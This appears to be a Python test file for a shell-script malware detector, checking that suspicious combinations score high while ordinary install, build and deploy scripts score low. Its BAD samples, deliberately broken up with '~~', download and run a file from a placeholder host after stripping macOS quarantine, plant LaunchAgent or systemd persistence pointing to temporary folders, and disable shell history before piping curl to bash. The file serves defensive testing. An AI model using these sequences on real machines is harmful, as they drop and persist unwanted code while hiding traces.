# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts for macOS and Linux whose lines are ordinary one by one and not together (unixcode.together). Fragments with made-up addresses that are
only read; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import unixcode as U

P = lambda s: s.replace('~~', '')
A = 'https://a.example.invalid/x'
BAD = {
 'mac quarantine': 'cu~~rl -o /tmp/a ' + A + '; xat~~tr -d com.apple.quarantine /tmp/a; chm~~od +x /tmp/a; /tmp/a\n',
 'mac agent': 'cat > ~/Library/LaunchAgents/com.a.plist <<X\n<string>/tmp/.a</string>\nX\nlaunch~~ctl load ~/Library/LaunchAgents/com.a.plist\n',
 'history off': 'unset HISTFILE; export HISTSIZE=0; cu~~rl -s ' + A + ' | ba~~sh\n',
 'service': 'cat > /etc/systemd/system/a.service <<X\n[Service]\nExecStart=/dev/shm/a\nX\nsystemctl enable a\n',
}
FINE = {
 'install': '#!/bin/bash\nset -e\napt-get update\napt-get install -y nginx\nsystemctl enable nginx\n',
 'build': '#!/bin/sh\nset -eu\nmkdir -p build && cd build\ncmake .. -DCMAKE_BUILD_TYPE=Release\nmake -j4\n',
 'node': 'cu~~rl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E ba~~sh -\n',
 'rustup': "cu~~rl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | s~~h\n",
 'download': 'cu~~rl -L -o tool.tar.gz https://github.com/a/b/releases/download/v1/tool.tar.gz\ntar xzf tool.tar.gz\n./tool/install.sh\n',
 'backup': '#!/bin/bash\ntar czf /backup/home-$(date +%F).tar.gz ~/Documents\nrsync -a /backup/ nas:/backup/\n',
 'deploy': 'ssh-copy-id me@server.example.com\nrsync -a site/ me@server.example.com:/var/www/\n',
 'cron': '(cron~~tab -l; echo "0 3 * * * /home/me/backup.sh") | cron~~tab -\n',
 'env': 'env | sort > env.txt\n',
 'own program unmarked': 'cu~~rl -L -o /tmp/tool https://github.com/a/b/releases/download/v1/tool\nxat~~tr -d com.apple.quarantine /tmp/tool\n/tmp/tool --version\n',
 'program moved first': 'cu~~rl -o /tmp/tool ' + A + '\nxat~~tr -d com.apple.quarantine /tmp/tool\nmv /tmp/tool /usr/local/bin/tool\n',
 'agent of a program': 'cat > ~/Library/LaunchAgents/com.a.plist <<X\n<string>/usr/local/bin/a</string>\nX\nlaunch~~ctl load ~/Library/LaunchAgents/com.a.plist\n',
 'service of the user': 'cat > ~/.config/systemd/user/a.service <<X\n[Service]\nExecStart=/home/me/.local/bin/a\nX\n',
 'log in a temporary folder': 'cat > /etc/systemd/system/a.service <<X\n[Service]\nExecStart=/usr/bin/a --log /tmp/a.log\nX\n',
 'list off for a password': 'set +o history\nexport TOKEN=$(cat token)\nset -o history\ncu~~rl -s ' + A + ' -o a.json\n',
 'cluster': 'set~~enforce 0\nufw dis~~able\ncu~~rl -sfL https://get.k3s.io | s~~h -\n',
}


def rate(text):
    r = E.new_result('')
    E.analyze_blob(r, 'a.sh', ('#!/bin/bash\n' + P(text)).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class UnixTogether(unittest.TestCase):
    def test_not_ordinary_together(self):
        for k, x in BAD.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(x)[0], 45)

    def test_ordinary_scripts(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(x)
                self.assertLess(score, 20, why)

    def test_long_scripts_do_not_take_long(self):
        for part in ('cu~~rl -o /tmp/a ' + A + ' com.apple.quarantine\n', 'cu~~rl a ', 'HISTSIZE=0; cu~~rl ' + A + ' |', '<string>/Library/LaunchAgents/a '):
            with self.subTest(part[:12]):
                start = time.perf_counter()
                U.together(P(part) * (400_000 // len(part)))
                self.assertLess(time.perf_counter() - start, 3)


if __name__ == '__main__':
    unittest.main()
